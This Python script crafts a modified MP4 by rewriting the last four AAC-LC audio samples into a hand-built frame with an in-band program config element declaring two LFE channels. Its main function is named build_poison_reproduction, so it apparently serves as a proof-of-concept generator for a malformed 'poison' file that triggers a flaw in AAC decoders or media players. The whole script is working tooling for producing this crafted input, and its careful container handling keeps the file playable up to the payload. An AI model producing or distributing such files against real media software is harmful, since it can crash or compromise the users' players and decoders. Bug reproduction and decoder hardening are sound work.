#!/usr/bin/env python3
"""Patch the last AAC-LC samples with an in-band two-LFE PCE, without FFmpeg.

The selected audio stays in the original track and uses its original sample
rate. Existing video, earlier audio samples, and sample timestamps are retained.
Supports ordinary self-contained, unencrypted, unfragmented AAC-LC mono or stereo MP4.
"""

import os
import shutil
import struct
import sys
from pathlib import Path

TAIL_SAMPLES = 4
MAX_MOOV_BYTES = 256 * 1024 * 1024
MAX_AUDIO_SAMPLES = 5_000_000
CONTAINERS = {b'moov', b'trak', b'edts', b'mdia', b'minf', b'stbl', b'dinf'}
SAMPLE_RATES = (96000, 88200, 64000, 48000, 44100, 32000, 24000,
                22050, 16000, 12000, 11025, 8000, 7350)


class FormatError(Exception):
    pass


class Box:
    def __init__(self, kind, payload=b'', children=None, extended=False):
        self.kind = kind
        self.payload = payload
        self.children = children
        self.extended = extended

    def encode(self):
        body = (b''.join(x.encode() for x in self.children)
                if self.children is not None else self.payload)
        n = len(body) + 8
        if self.extended or n > 0xffffffff:
            return struct.pack('>I4sQ', 1, self.kind, len(body) + 16) + body
        return struct.pack('>I4s', n, self.kind) + body


def parse_boxes(data, start=0, end=None):
    if end is None:
        end = len(data)
    boxes = []
    while start < end:
        if start + 8 > end:
            raise FormatError(f'Truncated box header at {start}')
        size, kind = struct.unpack_from('>I4s', data, start)
        extended, header = size == 1, 8
        if size == 1:
            if start + 16 > end:
                raise FormatError('Truncated extended size')
            size = struct.unpack_from('>Q', data, start + 8)[0]
            header = 16
        elif size == 0:
            size = end - start
        if size < header or start + size > end:
            raise FormatError(f'Invalid {kind!r} box at {start}')
        a, b = start + header, start + size
        children = parse_boxes(data, a, b) if kind in CONTAINERS else None
        boxes.append(Box(kind, data[a:b] if children is None else b'', children, extended))
        start = b
    return boxes


def walk(boxes):
    for box in boxes:
        yield box
        if box.children is not None:
            yield from walk(box.children)


def child(parent, kind, required=True):
    matches = [b for b in parent.children or [] if b.kind == kind]
    if len(matches) > 1 or (required and len(matches) != 1):
        raise FormatError(f'Expected {"one" if required else "at most one"} {kind!r} in {parent.kind!r}')
    return matches[0] if matches else None


def read_top(path):
    filesize = path.stat().st_size
    result = []
    with path.open('rb') as file:
        off = 0
        while off < filesize:
            if off + 8 > filesize:
                raise FormatError('Truncated top-level box')
            file.seek(off)
            raw = file.read(8)
            length, kind = struct.unpack('>I4s', raw)
            zero = length == 0
            header = 8
            if length == 1:
                v = file.read(8)
                if len(v) != 8:
                    raise FormatError('Truncated extended top-level box')
                length = struct.unpack('>Q', v)[0]
                header = 16
            elif zero:
                length = filesize - off
            if length < header or off + length > filesize:
                raise FormatError(f'Invalid top-level {kind!r} at {off}')
            if zero and length > 0xffffffff:
                raise FormatError('Cannot safely extend size-zero box above 4 GiB')
            result.append(dict(pos=off, kind=kind, size=length, header=header, zero=zero))
            off += length
    return result, filesize


def descriptor(data, pos, limit):
    if pos >= limit:
        raise FormatError('Missing MPEG-4 descriptor')
    tag = data[pos]
    pos += 1
    size = 0
    for _ in range(4):
        if pos >= limit:
            raise FormatError('Truncated descriptor size')
        byte = data[pos]
        pos += 1
        size = (size << 7) | (byte & 0x7f)
        if byte & 0x80 == 0:
            break
    else:
        raise FormatError('Invalid descriptor size')
    if pos + size > limit:
        raise FormatError('Descriptor exceeds parent')
    return tag, pos, pos + size


def read_aac_config(stbl):
    sd = child(stbl, b'stsd')
    data = sd.payload
    if len(data) < 8 or data[:4] != bytes(4) or struct.unpack_from('>I', data, 4)[0] != 1:
        raise FormatError('Selected audio track must have exactly one stsd entry')
    entry = data[8:]
    if (len(entry) < 36 or entry[4:8] != b'mp4a'
            or struct.unpack_from('>I', entry)[0] != len(entry)
            or entry[16:18] != bytes(2)):
        raise FormatError('Expected version-0 unencrypted mp4a sample entry')
    entry_channels = struct.unpack_from('>H', entry, 24)[0]
    if entry_channels not in (1, 2):
        raise FormatError('Expected mono or stereo mp4a output sample entry')
    boxes = parse_boxes(entry, 36, len(entry))
    esds = [b for b in boxes if b.kind == b'esds']
    if len(esds) != 1 or any(b.kind in (b'wave', b'sinf') for b in boxes):
        raise FormatError('Expected one direct esds, no encryption')
    payload = esds[0].payload
    if len(payload) < 4 or payload[:4] != bytes(4):
        raise FormatError('Expected version 0 esds')
    tag, start, end = descriptor(payload, 4, len(payload))
    if tag != 3 or end-start < 3 or payload[start+2] != 0:
        raise FormatError('Unsupported ES_Descriptor or flags')
    pos, configs = start+3, []
    while pos < end:
        tag, a, b = descriptor(payload, pos, end)
        if tag == 4:
            if b-a < 13 or payload[a] != 0x40:
                raise FormatError('Expected MPEG-4 Audio DecoderConfigDescriptor')
            inner = a+13
            while inner < b:
                typ, x, y = descriptor(payload, inner, b)
                if typ == 5:
                    config = payload[x:y]
                    bits = ''.join(f'{v:08b}' for v in config)
                    if len(bits) < 16:
                        raise FormatError('Truncated AAC-LC AudioSpecificConfig')
                    idx = int(bits[5:9], 2)
                    channels = int(bits[9:13], 2)
                    if (int(bits[:5], 2) != 2 or channels not in (1, 2)
                            or (channels == 2 and entry_channels != 2)
                            or idx >= len(SAMPLE_RATES) or bits[13:16] != '000'):
                        raise FormatError('Requires AAC-LC mono or stereo, 1024-sample frames')
                    extra = bits[16:]
                    if '1' in extra and (len(extra) < 17 or int(extra[:11], 2) != 0x2b7
                                         or int(extra[11:16], 2) != 5 or extra[16] != '0'
                                         or '1' in extra[17:]):
                        raise FormatError('SBR/PS or other AAC extensions are not supported')
                    configs.append(config)
                inner = y
        pos = b
    if len(configs) != 1:
        raise FormatError('Expected one AudioSpecificConfig')
    return configs[0]


def fullbox_version(data, label):
    if len(data) < 4 or data[0] not in (0,1):
        raise FormatError(f'Invalid {label} version')
    return data[0]


def track_id(tr):
    p = child(tr,b'tkhd').payload
    off = 20 if fullbox_version(p,'tkhd') else 12
    if len(p) < off+4:
        raise FormatError('Truncated tkhd')
    return struct.unpack_from('>I',p,off)[0]


def sample_sizes(stbl):
    stsz, stz2 = child(stbl,b'stsz',False),child(stbl,b'stz2',False)
    if (stsz is None) == (stz2 is None):
        raise FormatError('Expected stsz or stz2')
    box = stsz or stz2
    p = box.payload
    if len(p) < 12 or p[0] != 0:
        raise FormatError('Invalid sample sizes')
    if stsz:
        fixed, n = struct.unpack_from('>II',p,4)
        if not n or n > MAX_AUDIO_SAMPLES or len(p) != (12 if fixed else 12+4*n):
            raise FormatError('Invalid stsz entries')
        result = [fixed]*n if fixed else list(struct.unpack_from(f'>{n}I',p,12))
    else:
        field, n = p[7],struct.unpack_from('>I',p,8)[0]
        if not n or n > MAX_AUDIO_SAMPLES or field not in (4,8,16) or len(p) != 12+(n*field+7)//8:
            raise FormatError('Invalid stz2 entries')
        if field == 4:
            result = [(p[12+i//2] >> (4 if i%2==0 else 0)) & 15 for i in range(n)]
        elif field == 8:
            result = list(p[12:])
        else:
            result = list(struct.unpack_from(f'>{n}H',p,12))
    if any(not x for x in result):
        raise FormatError('Zero-sized audio sample')
    return result


def table_entries(box, width, label):
    p = box.payload
    if len(p) < 8 or p[0] != 0:
        raise FormatError(f'Invalid {label} table version')
    n = struct.unpack_from('>I',p,4)[0]
    if len(p) != 8+n*width:
        raise FormatError(f'Invalid {label} table size')
    return n


def read_chunks(stbl, sizes, mdat_ranges):
    co, co64 = child(stbl,b'stco',False), child(stbl,b'co64',False)
    if (co is None) == (co64 is None):
        raise FormatError('Expected stco or co64')
    offsets = co or co64
    width = 4 if co else 8
    n = table_entries(offsets,width,'chunk offsets')
    if not n:
        raise FormatError('Empty chunk offsets')
    fmt = 'I' if co else 'Q'
    offset_values = struct.unpack_from(f'>{n}{fmt}',offsets.payload,8)
    sc = child(stbl,b'stsc')
    k = table_entries(sc,12,'sample-to-chunk')
    rows = [struct.unpack_from('>III',sc.payload,8+12*i) for i in range(k)]
    if (not rows or rows[0][0] != 1
            or any(c == 0 or desc != 1 for _,c,desc in rows)
            or any(a[0] >= b[0] for a,b in zip(rows,rows[1:]))
            or rows[-1][0] > n):
        raise FormatError('Unsupported stsc entries: selected track must use description 1')
    index = row_id = 0
    chunks = []
    for num, off in enumerate(offset_values, 1):
        while row_id+1 < len(rows) and rows[row_id+1][0] <= num:
            row_id += 1
        samples_per_chunk = rows[row_id][1]
        if index + samples_per_chunk > len(sizes):
            raise FormatError('Chunk count exceeds sample count')
        end = off + sum(sizes[index:index+samples_per_chunk])
        if not any(a <= off and end <= b for a,b in mdat_ranges):
            raise FormatError('Audio chunk outside original mdat')
        chunks.append((off,index,samples_per_chunk))
        index += samples_per_chunk
    if index != len(sizes):
        raise FormatError('Some audio samples lack chunk mapping')
    return offsets,sc,chunks


def confirm_self_contained(track):
    dinf = child(child(child(track,b'mdia'),b'minf'),b'dinf')
    dref = child(dinf,b'dref')
    p = dref.payload
    if len(p) < 8 or p[:4] != b'\0'*4:
        raise FormatError('Unsupported dref version')
    refs = parse_boxes(p,8,len(p))
    if (len(refs) != struct.unpack_from('>I',p,4)[0]
            or not refs or any(r.kind != b'url ' or len(r.payload) < 4
                             or (int.from_bytes(r.payload[:4],'big') & 0xffffff) != 1
                             for r in refs)):
        raise FormatError('External media references not supported')


def write_output(src,dst,moov_info,new_moov,top,orig_stat,extra_mdat=b''):
    # Source bytes remain unchanged except the old moov type -> free; size-zero
    # top-level box sizes are made explicit so a newly appended moov is visible.
    substitutions = {moov_info['pos'] + 4: b'free'}
    for b in top:
        if b['zero']:
            substitutions[b['pos']] = struct.pack('>I',b['size'])
    dst.parent.mkdir(parents=True,exist_ok=True)
    created = False
    try:
        with src.open('rb') as inp,dst.open('xb') as out:
            created = True
            pos = 0
            for offset,replace in sorted(substitutions.items()):
                if offset < pos:
                    raise FormatError('Overlapping box header modifications')
                left = offset-pos
                while left:
                    data = inp.read(min(left,1024*1024))
                    if not data:
                        raise FormatError('Truncated input file')
                    out.write(data)
                    left -= len(data)
                old = inp.read(len(replace))
                if len(old) != len(replace):
                    raise FormatError('Truncated input box')
                out.write(replace)
                pos = offset+len(replace)
            while True:
                buf = inp.read(1024*1024)
                if not buf:
                    break
                out.write(buf)
            now = os.fstat(inp.fileno())
            if now.st_size != orig_stat.st_size or now.st_mtime_ns != orig_stat.st_mtime_ns:
                raise FormatError('Source changed during copy')
            out.write(extra_mdat)
            out.write(new_moov)
    except Exception:
        if created:
            try:
                dst.unlink()
            except OSError:
                pass
        raise


def log(level, message):
    prefix={'INFO':'[*]','SUCCESS':'[+]','ERROR':'[-]'}.get(level,'[*]')
    print(f'{prefix} {message}')


def build_inband_lfe2_frame(freq_idx,tag1=2,tag2=5):
    bits=[]
    def put(value,width):
        bits.extend((value>>i)&1 for i in range(width-1,-1,-1))
    for value,width in [(5,3),(0,4),(1,2),(freq_idx,4),(0,4),(0,4),(0,4),
                        (2,2),(0,3),(0,4),(0,1),(0,1),(0,1),(tag1,4),(tag2,4)]:
        put(value,width)
    while len(bits)%8:bits.append(0)
    put(0,8)
    for tag in (tag1,tag2):
        for value,width in [(3,3),(tag,4),(0,8),(0,11),(0,3)]:put(value,width)
    put(7,3)
    while len(bits)%8:bits.append(0)
    return bytes(sum(bits[i+j]<<(7-j) for j in range(8)) for i in range(0,len(bits),8))


def write_in_place_copy(src,dst,tail,frame,original_stat):
    dst.parent.mkdir(parents=True,exist_ok=True);created=False
    try:
        with src.open('rb') as inp,dst.open('xb') as out:
            created=True;shutil.copyfileobj(inp,out,1024*1024)
            now=os.fstat(inp.fileno())
            if now.st_size!=original_stat.st_size or now.st_mtime_ns!=original_stat.st_mtime_ns:
                raise FormatError('Input changed while copying')
            for offset,size in tail:
                out.seek(offset);out.write(frame+bytes(size-len(frame)))
    except Exception:
        if created:
            try:dst.unlink()
            except OSError:pass
        raise


def build_no_encoder(src,dst):
    src,dst=Path(src),Path(dst)
    if not src.is_file():raise FormatError(f'Input not found: {src}')
    if src.resolve()==dst.resolve() or dst.exists():raise FormatError('Output must be a new, different file')
    if dst.suffix.lower()!='.mp4':raise FormatError('Output must have .mp4 extension')
    stat=src.stat();top,size=read_top(src)
    if stat.st_size!=size:raise FormatError('Input changed while reading')
    if any(x['kind'] in (b'moof',b'mfra',b'sidx',b'ssix') for x in top):raise FormatError('Fragmented/indexed MP4 unsupported')
    moovs=[x for x in top if x['kind']==b'moov'];mdats=[x for x in top if x['kind']==b'mdat']
    if len(moovs)!=1 or not mdats:raise FormatError('Expected one moov and at least one mdat')
    info=moovs[0]
    if info['size']>MAX_MOOV_BYTES:raise FormatError('moov exceeds limit')
    with src.open('rb') as f:
        f.seek(info['pos']);raw=f.read(info['size'])
    if len(raw)!=info['size']:raise FormatError('Truncated moov')
    moov=parse_boxes(raw)[0];forbidden={b'mvex',b'pssh',b'senc',b'saio',b'saiz',b'iloc',b'encv',b'enca',b'tenc',b'sinf'}
    if {x.kind for x in walk([moov])}&forbidden:raise FormatError('Unsupported fragmented/encrypted metadata')
    tracks=[t for t in moov.children if t.kind==b'trak'];ids=[track_id(t) for t in tracks]
    if not ids or 0 in ids or len(ids)!=len(set(ids)):raise FormatError('Invalid track IDs')
    audio=[t for t in tracks if child(child(t,b'mdia'),b'hdlr').payload[8:12]==b'soun']
    video=[t for t in tracks if child(child(t,b'mdia'),b'hdlr').payload[8:12]==b'vide']
    if not audio or not video:raise FormatError('Requires video and an audio track')
    original=audio[0]
    confirm_self_contained(original)
    st=child(child(child(original,b'mdia'),b'minf'),b'stbl')
    sizes=sample_sizes(st);ranges=[(x['pos']+x['header'],x['pos']+x['size']) for x in mdats]
    offsets,sc,chunks=read_chunks(st,sizes,ranges)
    original_asc=read_aac_config(st)
    rate_idx=((original_asc[0]&7)<<1)|(original_asc[1]>>7)
    rate=SAMPLE_RATES[rate_idx]
    if len(sizes)<=TAIL_SAMPLES:raise FormatError('Audio is too short')
    frame=build_inband_lfe2_frame(rate_idx);cutoff=len(sizes)-TAIL_SAMPLES
    tail_indexed=[]
    for offset,first,count in reversed(chunks):
        end=first+count
        if end<=cutoff:break
        start=max(first,cutoff)
        cursor=offset+sum(sizes[first:start])
        for index in range(start,end):
            tail_indexed.append((index,cursor,sizes[index]))
            cursor+=sizes[index]
    tail=[(offset,length) for _,offset,length in sorted(tail_indexed)]
    if len(tail)!=TAIL_SAMPLES:raise FormatError('Audio tail sample mapping is incomplete')
    safe_direct=all(n>=len(frame) for _,n in tail)
    if safe_direct:
        # Do not overwrite bytes shared with another track.
        for other in tracks:
            if other is original:continue
            try:
                ost=child(child(child(other,b'mdia'),b'minf'),b'stbl')
                osizes=sample_sizes(ost);_,_,ochunks=read_chunks(ost,osizes,ranges)
                oranges=[(off,off+sum(osizes[first:first+count])) for off,first,count in ochunks]
                if any(off<b and a<off+n for off,n in tail for a,b in oranges):safe_direct=False;break
            except (FormatError,struct.error):
                safe_direct=False;break
    if safe_direct:
        write_in_place_copy(src,dst,tail,frame,stat)
        method='overwritten in existing samples'
    else:
        # Preserve all original offsets; append a tiny mdat and retarget only
        # the four final samples, retaining their count and original timing.
        new_offset=size+8;transformed=[]
        for off,first,count in chunks:
            keep=min(count,max(0,cutoff-first))
            if keep:transformed.append((off,keep,1))
        transformed.append((new_offset,TAIL_SAMPLES,1))
        rows=[]
        for i,(_,count,desc) in enumerate(transformed,1):
            if not rows or rows[-1][1:]!=(count,desc):rows.append((i,count,desc))
        values=[off for off,_,_ in transformed];wide=offsets.kind==b'co64' or max(values)>0xffffffff
        offsets.kind=b'co64' if wide else b'stco';fmt='Q' if wide else 'I'
        offsets.payload=offsets.payload[:4]+struct.pack('>I',len(values))+struct.pack(f'>{len(values)}{fmt}',*values)
        sc.payload=sc.payload[:4]+struct.pack('>I',len(rows))+b''.join(struct.pack('>III',*r) for r in rows)
        sz=child(st,b'stsz',False) or child(st,b'stz2',False)
        if sz is None:raise FormatError('Missing sample-size table')
        new_sizes=sizes[:-TAIL_SAMPLES]+[len(frame)]*TAIL_SAMPLES
        sz.kind=b'stsz';sz.payload=bytes(4)+struct.pack('>II',0,len(new_sizes))+struct.pack(f'>{len(new_sizes)}I',*new_sizes)
        media=frame*TAIL_SAMPLES;mdat=struct.pack('>I4s',len(media)+8,b'mdat')+media
        write_output(src,dst,info,moov.encode(),top,stat,mdat)
        method='retargeted to appended mdat'
    log('SUCCESS',f'Saved {dst}: in-band two-LFE PCE in last {TAIL_SAMPLES} AAC samples.')
    log('INFO',f'Input rate {rate} Hz (index {rate_idx}); {len(frame)}-byte frame; {method}.')


def build_poison_reproduction(input_file,output_file):
    try:
        build_no_encoder(input_file,output_file);return True
    except Exception as e:
        log('ERROR',f'{type(e).__name__}: {e}');return False


if __name__ == '__main__':
    if len(sys.argv)!=3:
        print('Usage: python mp4patch_no_ffmpeg.py <input.mp4> <output.mp4>',file=sys.stderr)
        sys.exit(1)
    sys.exit(0 if build_poison_reproduction(sys.argv[1],sys.argv[2]) else 1)
